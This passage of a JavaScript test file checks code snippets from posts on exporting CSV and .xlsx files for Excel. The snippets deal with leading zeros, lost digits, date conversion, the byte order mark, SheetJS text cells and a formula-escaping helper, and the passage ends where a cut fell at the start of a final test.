const xlCheck = new Function("const isNumberText = (text) => /^[+-]?\\d+(\\.\\d+)?$/.test(text);\nconst wholeDigits = (text) => text.replace(/^[+-]?0*/, \"\").split(\".\")[0].length;\n// Zeros at either end only set the size of a number, so they are not significant.\nconst significantDigits = (text) => text.replace(/[+.-]/g, \"\").replace(/^0+|0+$/g, \"\").length;\n\nconst MONTH = \"(jan(uary)?|feb(ruary)?|mar(ch)?|apr(il)?|may|june?|july?|aug(ust)?\" +\n  \"|sep(t(ember)?)?|oct(ober)?|nov(ember)?|dec(ember)?)\";\nconst DATE_SHAPES = [\n  new RegExp(`^${MONTH}[ ./-]?\\\\d{1,4}(,? \\\\d{4})?$`, \"i\"), // SEPT2, Mar-2026, Mar 5, 2026\n  new RegExp(`^\\\\d{1,4}[ ./-]?${MONTH}([ ./-]?\\\\d{1,4})?$`, \"i\"), // 2-Dec, 3MAR26\n  /^\\d{1,2}[/-](\\d{1,2}([/-]\\d{1,4})?|\\d{4})$/, // 12/2, 11-53, 1-2-3, 12/2026\n  /^\\d{4}[/-]\\d{1,2}([/-]\\d{1,2})?$/, // 2026-12, 2026-12-16\n];\n\nconst EXCEL_CHANGES = [\n  { change: \"loses its leading zeros\", test: (t) => /^[+-]?0\\d+(\\.\\d+)?$/.test(t) },\n  { change: \"loses its plus sign\", test: (t) => isNumberText(t) && t.startsWith(\"+\") },\n  { change: \"keeps only 15 significant digits\", test: (t) => isNumberText(t) && significantDigits(t) > 15 },\n  {\n    change: \"is shown in scientific notation\",\n    test: (t) => isNumberText(t) && wholeDigits(t) >= 12 && significantDigits(t) <= 15,\n  },\n  { change: \"becomes a number in scientific notation\", test: (t) => /^[+-]?\\d+(\\.\\d+)?E[+-]?\\d+$/i.test(t) },\n  { change: \"may become a date\", test: (t) => DATE_SHAPES.some((shape) => shape.test(t)) },\n];\n\n// Every way Excel may change this text when it opens the CSV ([] if none).\nfunction excelChanges(text) {\n  return EXCEL_CHANGES.filter((rule) => rule.test(text)).map((rule) => rule.change);\n}\n\n// rows: arrays of cells, header row first (the header is checked too).\n// skipColumns: header names to leave out, such as columns of real dates.\n// Checks strings and whole numbers (number or BigInt), because a CSV holds\n// both as plain digits. Returns one entry per cell Excel may change: row is the\n// row number a spreadsheet shows; column is the header text (undefined\n// for cells to the right of the last header).\nfunction findExcelChanges(rows, skipColumns = []) {\n  const found = [];\n  rows.forEach((row, r) => {\n    row.forEach((cell, c) => {\n      const column = rows[0][c];\n      const checked = typeof cell === \"string\" || typeof cell === \"bigint\" || Number.isInteger(cell);\n      if (!checked || skipColumns.includes(column)) return;\n      const value = String(cell);\n      const changes = excelChanges(value);\n      if (changes.length) found.push({ row: r + 1, column, value, changes });\n    });\n  });\n  return found;\n}\n" + "\nreturn { excelChanges, findExcelChanges, EXCEL_CHANGES };")();
const xlBomSrc = "// The byte order mark (BOM): the character U+FEFF at the very start of the\n// text. In UTF-8 it is written as the three bytes EF BB BF.\nconst BOM = \"\\ufeff\";\n\n// Browser only: save CSV text as a UTF-8 file that starts with a BOM.\n// csv: the text from your CSV writer, without a BOM.\nfunction downloadCsvForExcel(csv, filename) {\n  // A second BOM would become an invisible character in the first header.\n  if (csv.startsWith(BOM)) throw new Error(\"csv already starts with a BOM\");\n  const blob = new Blob([BOM + csv], { type: \"text/csv;charset=utf-8\" });\n  const url = URL.createObjectURL(blob);\n  const link = document.createElement(\"a\");\n  link.href = url;\n  link.download = filename;\n  link.click();\n  // Release the blob later, when the browser has had time to read it.\n  setTimeout(() => URL.revokeObjectURL(url), 10_000);\n}\n";
// The toXlsx function without the import line and the writeFile call.
const xlXlsxFn = "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\nfunction toText(value, column, rowNumber) {\n  if (value === null || value === undefined || typeof value === \"string\") return value;\n  if (typeof value === \"bigint\" || Number.isSafeInteger(value)) return String(value);\n  if (Number.isFinite(value) && !Number.isInteger(value)) return String(value);\n  // Dates and booleans have no single right text, and an integer above\n  // Number.MAX_SAFE_INTEGER may already have lost digits.\n  throw new TypeError(`${column}, row ${rowNumber}: pass this value as a string`);\n}\n\n// rows: arrays of cells, header row first. textColumns: header names whose\n// values must stay exactly as written, such as codes and IDs.\nfunction toXlsx(rows, textColumns) {\n  const header = rows[0] ?? [];\n  const indexes = textColumns.map((name) => {\n    const index = header.indexOf(name);\n    if (index === -1) throw new Error(\"No column named \" + name);\n    if (index !== header.lastIndexOf(name)) throw new Error(\"More than one column named \" + name);\n    return index;\n  });\n  const prepared = rows.map((row, r) =>\n    r === 0 ? row : row.map((value, c) => (indexes.includes(c) ? toText(value, header[c], r + 1) : value)),\n  );\n  const sheet = XLSX.utils.aoa_to_sheet(prepared); // strings become text cells\n  for (const c of indexes) {\n    for (let r = 1; r < rows.length; r++) {\n      const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n      // \"@\" is Excel's Text format: a value typed here later stays text too.\n      if (cell) cell.z = \"@\";\n    }\n  }\n  const workbook = XLSX.utils.book_new();\n  XLSX.utils.book_append_sheet(workbook, sheet, \"Export\");\n  return workbook;\n}\n\n// Browser: this starts a download.\nXLSX.writeFile(toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]), \"export.xlsx\");\n".replace('import * as XLSX from "xlsx";\n', "").split("\n// Browser: this")[0];
const toXlsx = new Function("XLSX", xlXlsxFn + "\nreturn toXlsx;")(xlX);
const xlTmp = () => xlFs.mkdtempSync(xlPath.join(xlOs.tmpdir(), "xl-"));
const xlRows = [
  ["Code", "Tracking", "Part", "Name", "Qty"],
  ["00123", "12345678901234567890", "12E3", "Caf\u00e9", 5],
  [7, "0.5", "SEPT2", "007 Bond", 0],
  [null, "", "1E5", "x", 1],
];
const xlCsv = xlRows.map((row) => row.map((v) => (v === null ? "" : '"' + String(v).replaceAll('"', '""') + '"')).join(",") + "\r\n").join("");

ok("xl: the mojibake line gives what the comment says", () => {
  const got = new Function("// \"Caf\u00e9\" saved as UTF-8 is the bytes 43 61 66 C3 A9. A program that reads\n// them as Windows-1252, a legacy Western encoding, turns the two bytes\n// of the accented letter into two characters.\nconst bytes = new TextEncoder().encode(\"Caf\\u00e9\");\nnew TextDecoder(\"windows-1252\").decode(bytes); // \"Caf\\u00c3\\u00a9\" (shows as Caf\u00c3\u00a9)\n".replace("new TextDecoder", "return new TextDecoder"))();
  assert.strictEqual(got, "Caf\u00c3\u00a9");
  assert("// \"Caf\u00e9\" saved as UTF-8 is the bytes 43 61 66 C3 A9. A program that reads\n// them as Windows-1252, a legacy Western encoding, turns the two bytes\n// of the accented letter into two characters.\nconst bytes = new TextEncoder().encode(\"Caf\\u00e9\");\nnew TextDecoder(\"windows-1252\").decode(bytes); // \"Caf\\u00c3\\u00a9\" (shows as Caf\u00c3\u00a9)\n".includes('"Caf\\u00c3\\u00a9" (shows as Caf\u00c3\u00a9)'));
});
ok("xl: Node writes the BOM as EF BB BF and readFileSync keeps it", () => {
  const dir = xlTmp(); const prev = process.cwd(); process.chdir(dir);
  try {
    const BOM = "\ufeff"; const csv = xlCsv;
    new Function("BOM", "csv", "writeFileSync", "// Node: writeFileSync writes a string as UTF-8, so the BOM becomes EF BB BF.\n// BOM is the constant above; csv is the text from your CSV writer.\nimport { writeFileSync } from \"node:fs\";\n\nwriteFileSync(\"export.csv\", BOM + csv);\n".replace('import { writeFileSync } from "node:fs";\n', ""))(BOM, csv, xlFs.writeFileSync);
    const bytes = xlFs.readFileSync("export.csv");
    assert.deepStrictEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
    assert(bytes.subarray(3).equals(Buffer.from(csv, "utf8")));
    const raw = xlFs.readFileSync("export.csv", "utf8");
    assert.strictEqual(raw[0], BOM);
    assert.strictEqual(raw.split(",")[0], '"\ufeffCode"'.replace('"\ufeff', '\ufeff"'));
    const strip = new Function("BOM", "readFileSync", "import { readFileSync } from \"node:fs\";\n\n// readFileSync(path, \"utf8\") keeps the BOM, so the first header would be\n// \"\\ufeffCode\", which is not equal to \"Code\". Remove it before parsing.\nconst stripBom = (text) => (text.startsWith(BOM) ? text.slice(1) : text);\n\nconst text = stripBom(readFileSync(\"export.csv\", \"utf8\"));\n".replace('import { readFileSync } from "node:fs";\n', "") + "\nreturn [text, stripBom];")(BOM, xlFs.readFileSync);
    assert.strictEqual(strip[0], csv);
    assert.strictEqual(strip[1]("Code"), "Code");
    assert.strictEqual(strip[1](BOM + BOM + "Code"), BOM + "Code"); // removes one only
    assert.strictEqual(new TextDecoder().decode(bytes), csv);
  } finally { process.chdir(prev); }
});
ok("xl: SheetJS keeps the BOM and the quotes from a string, not from bytes", () => {
  const text = "\ufeff" + xlCsv;
  const fromString = xlX.read(text, { type: "string" }).Sheets.Sheet1.A1.v;
  const fromBytes = xlX.read(Buffer.from(text, "utf8"), { type: "buffer" }).Sheets.Sheet1.A1.v;
  assert.strictEqual(fromBytes, "Code");
  assert.strictEqual(fromString, "\ufeff\"Code\"");
  assert.strictEqual(xlX.read(text.slice(1), { type: "string" }).Sheets.Sheet1.A1.v, "Code");
});
ok("xl: excelChange table rows give what the post says", () => {
  for (const [text, want] of [["00123", "loses its leading zeros"], ["01234567890123456789", "loses its leading zeros; keeps only 15 significant digits"], ["1234567890123456", "keeps only 15 significant digits"], ["4901234567894", "is shown in scientific notation"], ["+819012345678", "loses its plus sign; is shown in scientific notation"], ["-007", "loses its leading zeros"], ["12E3", "becomes a number in scientific notation"], ["SEPT2", "may become a date"], ["3-MAR", "may become a date"], ["12/2", "may become a date"], ["11-53", "may become a date"], ["0.5", "none"], ["12345678901", "none"], ["E12", "none"], ["MARK1", "none"], ["555-1234", "none"]]) {
    const got = xlCheck.excelChanges(text);
    assert.strictEqual(got.length ? got.join("; ") : "none", want, text);
  }
});
ok("xl: excelChanges edge cases", () => {
  const { excelChanges } = xlCheck;
  const LZ = "loses its leading zeros", LONG = "keeps only 15 significant digits", SHOWN = "is shown in scientific notation", PLUS = "loses its plus sign", SCI = "becomes a number in scientific notation";
  assert.deepStrictEqual(excelChanges("123456789012345"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("123456789012"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("12345678901.5"), []);
  assert.deepStrictEqual(excelChanges("+819012345678"), [PLUS, SHOWN]);
  assert.deepStrictEqual(excelChanges("+5"), [PLUS]);
  assert.deepStrictEqual(excelChanges("-12345678901234567890"), [LONG]);
  assert.deepStrictEqual(excelChanges("-1e5"), [SCI]);
  assert.deepStrictEqual(excelChanges("+81 90 1234 5678"), []);
  assert.deepStrictEqual(excelChanges("1234567890123456"), [LONG]);
  assert.deepStrictEqual(excelChanges("1.234567890123456"), [LONG]);
  assert.deepStrictEqual(excelChanges("0.123456789012345"), []);
  assert.deepStrictEqual(excelChanges("01234567890123456789"), [LZ, LONG]);
  assert.deepStrictEqual(excelChanges("0000000000000001234"), [LZ]);
  assert.deepStrictEqual(excelChanges("00"), [LZ]);
  assert.deepStrictEqual(excelChanges("1e5"), [SCI]);
  assert.deepStrictEqual(excelChanges("1E+05"), [SCI]);
  assert.deepStrictEqual(excelChanges("1.2.3"), []);
  assert.deepStrictEqual(excelChanges("00123\n"), []);
  assert.deepStrictEqual(excelChanges("0x1F"), []);
  assert.deepStrictEqual(excelChanges("1,234"), []);
  assert.strictEqual(xlCheck.EXCEL_CHANGES.length, 6);
  assert.deepStrictEqual(excelChanges("1000000000000000000"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("1.50000000000000000"), []);
  assert.deepStrictEqual(excelChanges("1234567890123450"), [SHOWN]);
  assert.deepStrictEqual(excelChanges("007.50"), [LZ]);
  assert.deepStrictEqual(excelChanges("-007"), [LZ]);
  for (const t of ["$5", "1,234", "5%", "TRUE", "2026-12-16 10:30", " 00123", "12:30", "1.2.2026", "1.10", "", "0", "12E"]) assert.deepStrictEqual(excelChanges(t), [], t);
});
ok("xl: the date rule reports date shapes and leaves other codes alone", () => {
  const { excelChanges } = xlCheck;
  for (const t of ["SEPT2", "MARCH1", "MAR1", "DEC1", "sep-2026", "September 5", "Mar 5, 2026", "Mar 5 2026", "2-Dec", "3MAR26", "16 December 2026",
    "12/2", "1/2", "3/4", "1/47", "11-53", "1-2-3", "12/2026", "12/16/2026", "2026-12", "2026-12-16", "JUN32", "MAY5", "JULY4"])
    assert.deepStrictEqual(excelChanges(t), ["may become a date"], t);
  for (const t of ["MARK1", "MAYO5", "SEPTA2", "DECK1", "MAR", "March", "555-1234", "123-45", "1234-5678", "SKU-10", "A1-2", "AUG12345", "12-", "1/2/3/4", "SEPT2\n"])
    assert.deepStrictEqual(excelChanges(t), [], t);
});
ok("xl: findExcelChanges example gives what the comment says", () => {
  const src = "const rows = [\n  [\"Code\", \"Tracking\", \"Part\", \"Shipped\", \"Qty\"],\n  [\"00123\", \"12345678901234567890\", \"12E3\", \"2026-12-16\", 5],\n  [\"123\", \"0.5\", \"SEPT2\", \"2026-12-17\", 0],\n];\nconst found = findExcelChanges(rows, [\"Shipped\"]);\n// [\n//   { row: 2, column: \"Code\", value: \"00123\", changes: [\"loses its leading zeros\"] },\n//   { row: 2, column: \"Tracking\", value: \"12345678901234567890\", changes: [\"keeps only 15 significant digits\"] },\n//   { row: 2, column: \"Part\", value: \"12E3\", changes: [\"becomes a number in scientific notation\"] },\n//   { row: 3, column: \"Part\", value: \"SEPT2\", changes: [\"may become a date\"] }\n// ]\n\nconst columns = [...new Set(found.map((item) => item.column))];\n// [\"Code\", \"Tracking\", \"Part\"]\n";
  const [first, second] = src.split("\n\nconst columns = ");
  const parse = (text) => eval("(" + text.split("\n").filter((l) => l.startsWith("//")).map((l) => l.slice(3)).join("\n") + ")");
  const [found, columns, rows] = new Function("findExcelChanges", src + "\nreturn [found, columns, rows];")(xlCheck.findExcelChanges);
  assert.deepStrictEqual(found, parse(first));
  assert.deepStrictEqual(columns, parse(second));
  // Without skipColumns the real dates are reported too.
  assert.strictEqual(xlCheck.findExcelChanges(rows).filter((f) => f.column === "Shipped").length, 2);
  // The reported columns work as textColumns.
  assert.strictEqual(toXlsx(rows, columns).Sheets.Export.C3.v, "SEPT2");
});
ok("xl: findExcelChanges checks the header, skips numbers and handles ragged rows", () => {
  const got = xlCheck.findExcelChanges([["007", "Name"], [123, "00", "0012"], []]);
  const LZ = ["loses its leading zeros"];
  assert.deepStrictEqual(got, [
    { row: 1, column: "007", value: "007", changes: LZ },
    { row: 2, column: "Name", value: "00", changes: LZ },
    { row: 2, column: undefined, value: "0012", changes: LZ },
  ]);
  assert.deepStrictEqual(xlCheck.findExcelChanges([]), []);
  // Whole numbers and BigInt become the same digits in a CSV; other values are skipped.
  const nums = xlCheck.findExcelChanges([["A"], [4901234567894], [12345678901234567890n], [0.1 + 0.2], [null], [true], [5], [NaN]]);
  assert.deepStrictEqual(nums.map((f) => [f.row, f.value, f.changes]), [
    [2, "4901234567894", ["is shown in scientific notation"]],
    [3, "12345678901234567890", ["keeps only 15 significant digits"]],
  ]);
});
ok("xl: toXlsx writes text cells that SheetJS reads back exactly", () => {
  const wb = toXlsx(xlRows, ["Code", "Tracking", "Part"]);
  const back = xlX.read(xlX.write(wb, { type: "buffer", bookType: "xlsx" }), { type: "buffer", cellNF: true });
  assert.deepStrictEqual(back.SheetNames, ["Export"]);
  const s = back.Sheets.Export;
  for (const [a, v] of [["A2", "00123"], ["B2", "12345678901234567890"], ["C2", "12E3"], ["A3", "7"], ["B3", "0.5"], ["C3", "SEPT2"], ["B4", ""], ["C4", "1E5"]]) {
    assert.strictEqual(s[a].t, "s", a); assert.strictEqual(s[a].v, v, a); assert.strictEqual(s[a].z, "@", a);
  }
  assert.strictEqual(s.A4, undefined); // null stays empty
  assert.strictEqual(s.E2.t, "n"); assert.strictEqual(s.E2.v, 5);
  assert.strictEqual(s.D2.v, "Caf\u00e9");
  assert.strictEqual(s.A1.v, "Code");
  assert.notStrictEqual(String(Number("12345678901234567890")), "12345678901234567890");
});
ok("xl: toXlsx rejects what it cannot write", () => {
  assert.throws(() => toXlsx(xlRows, ["Code", "SKU"]), (e) => e instanceof Error && e.message === "No column named SKU");
  assert.throws(() => toXlsx([], ["Code"]), /No column named Code/);
  assert.throws(() => toXlsx([["Code"], [new Date(0)]], ["Code"]), (e) => e instanceof TypeError && e.message === "Code, row 2: pass this value as a string");
  assert.throws(() => toXlsx([["Code"], [true]], ["Code"]), /row 2: pass this/);
  assert.throws(() => toXlsx([["Code"], [NaN]], ["Code"]), /row 2: pass this/);
  assert.throws(() => toXlsx([["Code"], ["a"], [Infinity]], ["Code"]), /Code, row 3: pass this/);
  assert.throws(() => toXlsx([["Code"], [Number("12345678901234567890")]], ["Code"]), /row 2: pass this/);
  assert.strictEqual(toXlsx([["Code"], [12345678901234567890n]], ["Code"]).Sheets.Export.A2.v, "12345678901234567890");
  assert.strictEqual(toXlsx([["Code"], [1.5]], ["Code"]).Sheets.Export.A2.v, "1.5");
  const iso = toXlsx([["Code", "Day"], ["1", "2026-12-16"]], ["Code"]).Sheets.Export.B2;
  assert.deepStrictEqual([iso.t, iso.v], ["s", "2026-12-16"]);
  assert.throws(() => toXlsx([["Code", "Code"], ["1", "2"]], ["Code"]), (e) => e.message === "More than one column named Code");
  assert.strictEqual(toXlsx([["A", "A", "Code"], [1, 2, "03"]], ["Code"]).Sheets.Export.C2.v, "03");
  assert.strictEqual(toXlsx([["Code"], [7]], ["Code"]).Sheets.Export.A2.w, undefined);
  const plain = toXlsx(xlRows, []);
  assert.strictEqual(plain.Sheets.Export.A3.t, "n");
});
ok("xl: XLSX.writeFile from the snippet writes export.xlsx in Node", () => {
  const dir = xlTmp(); const prev = process.cwd(); process.chdir(dir);
  try {
    new Function("XLSX", "rows", "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\nfunction toText(value, column, rowNumber) {\n  if (value === null || value === undefined || typeof value === \"string\") return value;\n  if (typeof value === \"bigint\" || Number.isSafeInteger(value)) return String(value);\n  if (Number.isFinite(value) && !Number.isInteger(value)) return String(value);\n  // Dates and booleans have no single right text, and an integer above\n  // Number.MAX_SAFE_INTEGER may already have lost digits.\n  throw new TypeError(`${column}, row ${rowNumber}: pass this value as a string`);\n}\n\n// rows: arrays of cells, header row first. textColumns: header names whose\n// values must stay exactly as written, such as codes and IDs.\nfunction toXlsx(rows, textColumns) {\n  const header = rows[0] ?? [];\n  const indexes = textColumns.map((name) => {\n    const index = header.indexOf(name);\n    if (index === -1) throw new Error(\"No column named \" + name);\n    if (index !== header.lastIndexOf(name)) throw new Error(\"More than one column named \" + name);\n    return index;\n  });\n  const prepared = rows.map((row, r) =>\n    r === 0 ? row : row.map((value, c) => (indexes.includes(c) ? toText(value, header[c], r + 1) : value)),\n  );\n  const sheet = XLSX.utils.aoa_to_sheet(prepared); // strings become text cells\n  for (const c of indexes) {\n    for (let r = 1; r < rows.length; r++) {\n      const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n      // \"@\" is Excel's Text format: a value typed here later stays text too.\n      if (cell) cell.z = \"@\";\n    }\n  }\n  const workbook = XLSX.utils.book_new();\n  XLSX.utils.book_append_sheet(workbook, sheet, \"Export\");\n  return workbook;\n}\n\n// Browser: this starts a download.\nXLSX.writeFile(toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]), \"export.xlsx\");\n".replace('import * as XLSX from "xlsx";\n', ""))(xlX, xlRows);
    assert.strictEqual(xlX.readFile("export.xlsx").Sheets.Export.A2.v, "00123");
  } finally { process.chdir(prev); }
});
ok("xl: the Node snippet works as an ES module with the installed SheetJS", () => {
  const { execFileSync } = require("child_process");
  const dir = xlTmp();
  xlFs.mkdirSync(xlPath.join(dir, "node_modules"));
  const pkg = xlPath.dirname(require.resolve(process.env.XLSX_MODULE || "xlsx"));
  xlFs.symlinkSync(pkg, xlPath.join(dir, "node_modules", "xlsx"));
  // The real import lines run here; only the browser call is left out.
  const src = "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\nfunction toText(value, column, rowNumber) {\n  if (value === null || value === undefined || typeof value === \"string\") return value;\n  if (typeof value === \"bigint\" || Number.isSafeInteger(value)) return String(value);\n  if (Number.isFinite(value) && !Number.isInteger(value)) return String(value);\n  // Dates and booleans have no single right text, and an integer above\n  // Number.MAX_SAFE_INTEGER may already have lost digits.\n  throw new TypeError(`${column}, row ${rowNumber}: pass this value as a string`);\n}\n\n// rows: arrays of cells, header row first. textColumns: header names whose\n// values must stay exactly as written, such as codes and IDs.\nfunction toXlsx(rows, textColumns) {\n  const header = rows[0] ?? [];\n  const indexes = textColumns.map((name) => {\n    const index = header.indexOf(name);\n    if (index === -1) throw new Error(\"No column named \" + name);\n    if (index !== header.lastIndexOf(name)) throw new Error(\"More than one column named \" + name);\n    return index;\n  });\n  const prepared = rows.map((row, r) =>\n    r === 0 ? row : row.map((value, c) => (indexes.includes(c) ? toText(value, header[c], r + 1) : value)),\n  );\n  const sheet = XLSX.utils.aoa_to_sheet(prepared); // strings become text cells\n  for (const c of indexes) {\n    for (let r = 1; r < rows.length; r++) {\n      const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n      // \"@\" is Excel's Text format: a value typed here later stays text too.\n      if (cell) cell.z = \"@\";\n    }\n  }\n  const workbook = XLSX.utils.book_new();\n  XLSX.utils.book_append_sheet(workbook, sheet, \"Export\");\n  return workbook;\n}\n\n// Browser: this starts a download.\nXLSX.writeFile(toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]), \"export.xlsx\");\n".split("\n// Browser: this")[0] + "\nconst rows = " + JSON.stringify(xlRows) + ";\n" + "import { writeFileSync } from \"node:fs\";\n\nconst workbook = toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]);\nwriteFileSync(\"export.xlsx\", XLSX.write(workbook, { type: \"buffer\", bookType: \"xlsx\" }));\n";
  xlFs.writeFileSync(xlPath.join(dir, "run.mjs"), src);
  execFileSync(process.execPath, ["run.mjs"], { cwd: dir, stdio: "pipe" });
  assert.strictEqual(xlX.read(xlFs.readFileSync(xlPath.join(dir, "export.xlsx")), { type: "buffer" }).Sheets.Export.A2.v, "00123");
});
ok("xl: LibreOffice Calc converts the CSV and keeps the .xlsx text", () => {
  const { execFileSync } = require("child_process");
  try { execFileSync("soffice", ["--version"], { encoding: "utf8" }); }
  catch (e) { if (process.env.CI) throw e; console.log("SKIP xl libreoffice (no soffice)"); return; }
  const dir = xlTmp();
  const run = (args) => execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", ...args, "--outdir", dir], { stdio: "pipe", timeout: 90000 });
  xlFs.writeFileSync(xlPath.join(dir, "export.csv"), "\ufeff" + xlCsv);
  run(["--infilter=CSV:44,34,76,1", "--convert-to", "xlsx", xlPath.join(dir, "export.csv")]);
  const c = xlX.readFile(xlPath.join(dir, "export.xlsx")).Sheets;
  const cs = c[Object.keys(c)[0]];
  assert.strictEqual(cs.A1.v, "Code"); // the BOM is not part of the header
  assert.strictEqual(cs.D2.v, "Caf\u00e9");
  assert.strictEqual(cs.A2.t, "n"); assert.strictEqual(cs.A2.v, 123);
  assert.strictEqual(cs.B2.t, "n"); assert.notStrictEqual(String(cs.B2.v), "12345678901234567890");
  assert.strictEqual(cs.C2.t, "n"); assert.strictEqual(cs.C2.v, 12000);
  assert.strictEqual(cs.B3.v, 0.5); assert.strictEqual(cs.C3.t, "s"); // SEPT2 stays text in Calc, as the post says
  const pre = xlPath.join(dir, "p"); xlFs.mkdirSync(pre);
  xlFs.writeFileSync(xlPath.join(pre, "prefix.csv"), '"Code"\r\n"\'00123"\r\n"\t00123"\r\n"1.10"\r\n"+819012345678"\r\n');
  execFileSync("soffice", ["-env:UserInstallation=file://" + dir + "/profile", "--headless", "--infilter=CSV:44,34,76,1", "--convert-to", "xlsx", "--outdir", pre, xlPath.join(pre, "prefix.csv")], { stdio: "pipe", timeout: 90000 });
  const ps = Object.values(xlX.readFile(xlPath.join(pre, "prefix.xlsx")).Sheets)[0];
  assert.deepStrictEqual([ps.A2.t, ps.A2.v, ps.A3.t, ps.A3.v], ["s", "'00123", "s", "\t00123"]);
  assert.deepStrictEqual([ps.A4.t, ps.A4.v], ["n", 1.1]);
  assert.deepStrictEqual([ps.A5.t, ps.A5.v], ["n", 819012345678]);
  const sub = xlPath.join(dir, "x"); xlFs.mkdirSync(sub);
  xlFs.writeFileSync(xlPath.join(sub, "ours.xlsx"), xlX.write(toXlsx(xlRows, ["Code", "Tracking", "Part"]), { type: "buffer", bookType: "xlsx" }));
  run(["--convert-to", "ods", xlPath.join(sub, "ours.xlsx")]);
  const o = xlX.readFile(xlPath.join(dir, "ours.ods")).Sheets;
  const os = o[Object.keys(o)[0]];
  for (const [a, v] of [["A2", "00123"], ["B2", "12345678901234567890"], ["C2", "12E3"], ["C3", "SEPT2"]]) { assert.strictEqual(os[a].t, "s", a); assert.strictEqual(os[a].v, v, a); }
});
ok("xl: downloads, BOM handling and toXlsx in Chromium", async () => {
  let chromium;
  try { ({ chromium } = require("playwright")); } catch (e) { if (process.env.CI) throw e; console.log("SKIP xl chromium (no playwright)"); return; }
  const browser = await chromium.launch();
  try {
    const page = await browser.newPage({ acceptDownloads: true });
    const csv = xlCsv;
    const [download] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, csv]) => { new Function("csv", src + "\ndownloadCsvForExcel(csv, 'export.csv');")(csv); }, [xlBomSrc, csv]),
    ]);
    assert.strictEqual(download.suggestedFilename(), "export.csv");
    const bytes = xlFs.readFileSync(await download.path());
    assert.deepStrictEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
    assert(bytes.subarray(3).equals(Buffer.from(csv, "utf8")));
    // Without "BOM +", the charset in the type adds nothing.
    const [plain] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, csv]) => { new Function("csv", src.replace("[BOM + csv]", "[csv]") + "\ndownloadCsvForExcel(csv, 'plain.csv');")(csv); }, [xlBomSrc, csv]),
    ]);
    assert(xlFs.readFileSync(await plain.path()).equals(Buffer.from(csv, "utf8")));
    const got = await page.evaluate(async ([src, csv]) => {
      let error = null;
      try { new Function("csv", src + "\ndownloadCsvForExcel(BOM + csv, 'x.csv');")(csv); } catch (e) { error = e.message; }
      const bytes = new Uint8Array([0xef, 0xbb, 0xbf, ...new TextEncoder().encode(csv)]);
      return [error, await new File([bytes], "a.csv").text(), new TextDecoder().decode(bytes)];
    }, [xlBomSrc, csv]);
    assert.deepStrictEqual(got, ["csv already starts with a BOM", csv, csv]);
    await page.addScriptTag({ path: xlPath.join(xlPath.dirname(require.resolve(process.env.XLSX_MODULE || "xlsx")), "dist", "xlsx.full.min.js") });
    const [xdl] = await Promise.all([
      page.waitForEvent("download"),
      page.evaluate(([src, rows]) => { new Function("rows", src.replace('import * as XLSX from "xlsx";\n', ""))(rows); }, ["// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\nfunction toText(value, column, rowNumber) {\n  if (value === null || value === undefined || typeof value === \"string\") return value;\n  if (typeof value === \"bigint\" || Number.isSafeInteger(value)) return String(value);\n  if (Number.isFinite(value) && !Number.isInteger(value)) return String(value);\n  // Dates and booleans have no single right text, and an integer above\n  // Number.MAX_SAFE_INTEGER may already have lost digits.\n  throw new TypeError(`${column}, row ${rowNumber}: pass this value as a string`);\n}\n\n// rows: arrays of cells, header row first. textColumns: header names whose\n// values must stay exactly as written, such as codes and IDs.\nfunction toXlsx(rows, textColumns) {\n  const header = rows[0] ?? [];\n  const indexes = textColumns.map((name) => {\n    const index = header.indexOf(name);\n    if (index === -1) throw new Error(\"No column named \" + name);\n    if (index !== header.lastIndexOf(name)) throw new Error(\"More than one column named \" + name);\n    return index;\n  });\n  const prepared = rows.map((row, r) =>\n    r === 0 ? row : row.map((value, c) => (indexes.includes(c) ? toText(value, header[c], r + 1) : value)),\n  );\n  const sheet = XLSX.utils.aoa_to_sheet(prepared); // strings become text cells\n  for (const c of indexes) {\n    for (let r = 1; r < rows.length; r++) {\n      const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n      // \"@\" is Excel's Text format: a value typed here later stays text too.\n      if (cell) cell.z = \"@\";\n    }\n  }\n  const workbook = XLSX.utils.book_new();\n  XLSX.utils.book_append_sheet(workbook, sheet, \"Export\");\n  return workbook;\n}\n\n// Browser: this starts a download.\nXLSX.writeFile(toXlsx(rows, [\"Code\", \"Tracking\", \"Part\"]), \"export.xlsx\");\n", xlRows]),
    ]);
    assert.strictEqual(xdl.suggestedFilename(), "export.xlsx");
    const s = xlX.read(xlFs.readFileSync(await xdl.path()), { type: "buffer" }).Sheets.Export;
    assert.strictEqual(s.A2.v, "00123"); assert.strictEqual(s.B2.v, "12345678901234567890"); assert.strictEqual(s.A3.v, "7");
  } finally { await browser.close(); }
});
ok("xl: escapeFormula from the formula post turns =\"00123\" into text", () => {
  const escapeFormula = new Function("// First characters that make a spreadsheet read a cell as a formula,\n// from OWASP's list: = + - @, tab and carriage return.\nconst FORMULA_START = /^[=+\\-@\\t\\r]/;\n\n// Puts a single quote in front of text that could be read as a formula.\n// Text that already starts with a quote gets one too, so that\n// unescapeFormula (step 3) can always undo this exactly.\nfunction escapeFormula(text) {\n  return FORMULA_START.test(text) || text.startsWith(\"'\") ? \"'\" + text : text;\n}\n" + "\nreturn escapeFormula;")();
  assert.strictEqual(escapeFormula('="00123"'), "'=\"00123\"");
  assert.strictEqual(String(1e21), "1e+21");
});
ok("xl: snippets have no invisible characters", () => {
